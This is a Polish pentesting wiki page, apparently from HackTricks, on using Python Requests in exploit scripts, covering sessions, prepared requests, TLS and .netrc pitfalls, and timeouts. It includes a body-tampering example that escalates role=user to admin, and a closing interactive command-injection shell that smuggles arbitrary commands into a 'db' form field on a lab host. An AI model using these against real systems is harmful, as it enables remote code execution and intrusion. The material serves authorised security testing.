# <span class="translation-source-anchor" id="web-requests"></span>Żądania HTTP

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="python-requests"></span>Requests w Pythonie

Te przykłady używają udokumentowanych argumentów żądań, właściwości odpowiedzi, krotek plików multipart oraz sesji biblioteki Requests.<sup>[[1]](#references)</sup> Przykłady z `verify=False` wyłączają weryfikację certyfikatu TLS i należy ich używać wyłącznie w kontrolowanych testach.<sup>[[1]](#references)</sup>

```python
import random
import re
import string

import requests

url = "http://example.com:80/some/path.php"
params = {"p1":"value1", "p2":"value2"}
headers = {"User-Agent": "fake User Agent", "Fake header": "True value"}
cookies = {"PHPSESSID": "1234567890abcdef", "FakeCookie123": "456"}
proxies = {'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

#Regular Get requests sending parameters (params)
gr = requests.get(url, params=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True)

code = gr.status_code
ret_headers = gr.headers
body_byte = gr.content
body_text = gr.text
ret_cookies = gr.cookies
is_redirect = gr.is_redirect
is_permanent_redirect = gr.is_permanent_redirect
float_seconds = gr.elapsed.total_seconds()

#Regular Post requests sending parameters (data)
pr = requests.post(url, data=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Json Post requests sending parameters(json)
pr = requests.post(url, json=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Post request sending a file(files) and extra values
filedict = {"<FILE_PARAMETER_NAME>" : ("filename.png", open("filename.png", 'rb').read(), "image/png")}
pr = requests.post(url, data={"submit": "submit"}, files=filedict)

#Useful for presenting results in boolean/time based injections
print(f"\rflag: {flag}{char}", end="")




##### Example Functions
target = "http://10.10.10.10:8000"
proxies = {}
s = requests.Session()

def register(username, password):
    resp = s.post(target + "/register", data={"username":username, "password":password, "submit": "Register"}, proxies=proxies, verify=0)
    return resp

def login(username, password):
    resp = s.post(target + "/login", data={"username":username, "password":password, "submit": "Login"}, proxies=proxies, verify=0)
    return resp

def get_info(name):
    resp = s.post(target + "/projects", data={"name":name, }, proxies=proxies, verify=0)
    guid = re.match('<a href="\/info\/([^"]*)">' + name + '</a>', resp.text)[1]
    return guid

def upload(guid, filename, data):
    resp = s.post(target + "/upload/" + guid, data={"submit": "upload"}, files={"file":(filename, data)}, proxies=proxies, verify=0)
    guid = re.match('"' + filename + '": "([^"]*)"', resp.text)[1]
    return guid

def json_search(guid, search_string):
    resp = s.post(target + "/api/search/" + guid + "/", json={"search":search_string}, headers={"Content-Type": "application/json"}, proxies=proxies, verify=0)
    return resp.json()

def get_random_string(guid, path):
    return ''.join(random.choice(string.ascii_letters) for i in range(10))
```

## <span class="translation-source-anchor" id="prepared-requests-for-payload-control"></span>Przygotowane żądania umożliwiające kontrolę ładunku

Obiekt `PreparedRequest` udostępnia końcowy adres URL, nagłówki i zakodowane ciało przed wysłaniem żądania. Utwórz go za pomocą `Session.prepare_request()` (zamiast `Request.prepare()`), gdy trzeba zastosować pliki cookie sesji lub uwierzytelnianie; jeśli przygotowane żądanie ma również uwzględniać ustawienia serwera proxy/CA ze środowiska, jawnie połącz je za pomocą `merge_environment_settings()`.<sup>[[1]](#references)</sup>

```python
s = requests.Session()
req = requests.Request("POST", url, data=b"role=user")
prepped = s.prepare_request(req)
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))

env = s.merge_environment_settings(prepped.url, {}, None, None, None)
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False, **env)
print(r.request.headers)
print(r.request.body)
```

Przydaje się to, gdy exploit wymaga niestandardowego kodowania lub gdy chcesz porównać skonstruowany ładunek z żądaniem przechowywanym w `response.request`. Nie jest to mechanizm obsługi surowego HTTP: biblioteka Requests przechowuje nagłówki w mapowaniu nieuwzględniającym wielkości liter, więc przypisanie nagłówka o tej samej nazwie zastępuje poprzednią wartość. W przypadku nieprawidłowych wierszy żądań lub różnych, powielonych pól `Content-Length`/`Transfer-Encoding`, potrzebnych do [testów przemycania żądań HTTP](../../pentesting-web/http-request-smuggling/README.md), użyj nadawcy niższego poziomu.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="session-isolation-implicit-credentials-and-tls-state"></span>Izolacja sesji, niejawne dane uwierzytelniające i stan TLS

Domyślnie sesja ufa konfiguracji środowiska. Jeśli nie podano jawnych danych uwierzytelniających, biblioteka Requests może pobrać dane uwierzytelniające Basic z `.netrc`; może również zaimportować konfigurację serwera proxy oraz ścieżki do pakietów CA ze zmiennych środowiskowych. W skryptach pobierających dane z adresów URL kontrolowanych przez atakującego wyłącz te niejawne źródła danych i jawnie skonfiguruj tylko zamierzony serwer proxy/CA laboratorium. W wersjach wcześniejszych niż 2.32.4 złośliwie spreparowany adres URL mógł spowodować wybranie danych uwierzytelniających `.netrc` dla niewłaściwego hosta. Jeśli aktualizacja jest niemożliwa, udokumentowanym obejściem jest `Session.trust_env = False`.<sup>[[1]](#references)[[4]](#references)</sup>

```python
s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem"  # Prefer a lab CA over verify=False
s.proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
```

Sesję używającą `verify=False` trzymaj oddzielnie od sesji wymagających weryfikacji TLS. W wersjach Requests wcześniejszych niż 2.32.0 połączenie otwarte początkowo z `verify=False` mogło zostać ponownie użyte w kolejnych żądaniach do tego samego źródła, nawet jeśli te żądania określały `verify=True`; aktualizacja rozwiązuje ten problem ze stanem puli, ale izolacja ułatwia również audyt skryptów exploitów.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="reliable-exploit-loops"></span>Niezawodne pętle exploitów

Biblioteka Requests domyślnie nie ustawia limitu czasu. Limit czasu `(connect, read)` nie jest całkowitym limitem czasu działania: składnik odczytu określa, jak długo klient czeka między odebranymi bajtami. Wyłącz automatyczne przekierowania, gdy wartość `Location` jest kontrolowana przez cel, a następnie zweryfikuj każdy kolejny adres przed wysłaniem nowego żądania; jeśli przekierowania są włączone, sprawdź `response.history`. W przypadku dużych lub potencjalnie szkodliwych odpowiedzi ustaw `stream=True`, iteruj po ograniczonych porcjach i zamknij odpowiedź za pomocą menedżera kontekstu, aby zwolnić połączenie z puli.<sup>[[1]](#references)</sup>

```python
limit = 2 * 1024 * 1024
body = bytearray()

with s.get(url, timeout=(3.05, 10), allow_redirects=False, stream=True) as r:
    print(r.status_code, r.headers.get("Location"))
    for chunk in r.iter_content(64 * 1024):
        if len(body) + len(chunk) > limit:
            raise ValueError("response exceeds limit")
        body.extend(chunk)
```

## <span class="translation-source-anchor" id="python-cmd-to-exploit-an-rce"></span>Polecenie w Pythonie do wykorzystania RCE

Pętla poleceń dziedziczy po klasie `Cmd` z Pythona; metoda `default` obsługuje nierozpoznane prefiksy poleceń, `cmdloop` przekazuje wiersze wejściowe do odpowiednich metod, a `re.DOTALL` pozwala wzorcowi ekstrakcji obejmować wiele wierszy.<sup>[[2]](#references)[[3]](#references)</sup>

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://10.10.10.127/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1


term = Terminal()
term.cmdloop()
```



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Interfejs programisty Requests](https://requests.readthedocs.io/en/stable/api/)
- [2] [Python `cmd` — Obsługa interpreterów poleceń przetwarzających wiersze](https://docs.python.org/3/library/cmd.html)
- [3] [Python `re` — Operacje na wyrażeniach regularnych](https://docs.python.org/3/library/re.html)
- [4] [Requests podatne na wyciek danych uwierzytelniających `.netrc` przez złośliwe adresy URL](https://github.com/psf/requests/security/advisories/GHSA-9hjg-9r4m-mvj7)
- [5] [Obiekt `Session` biblioteki Requests nie weryfikuje żądań po wysłaniu pierwszego żądania z ustawieniem `verify=False`](https://github.com/psf/requests/security/advisories/GHSA-9wx4-h78v-vm56)
{{#include ../../banners/hacktricks-training.md}}
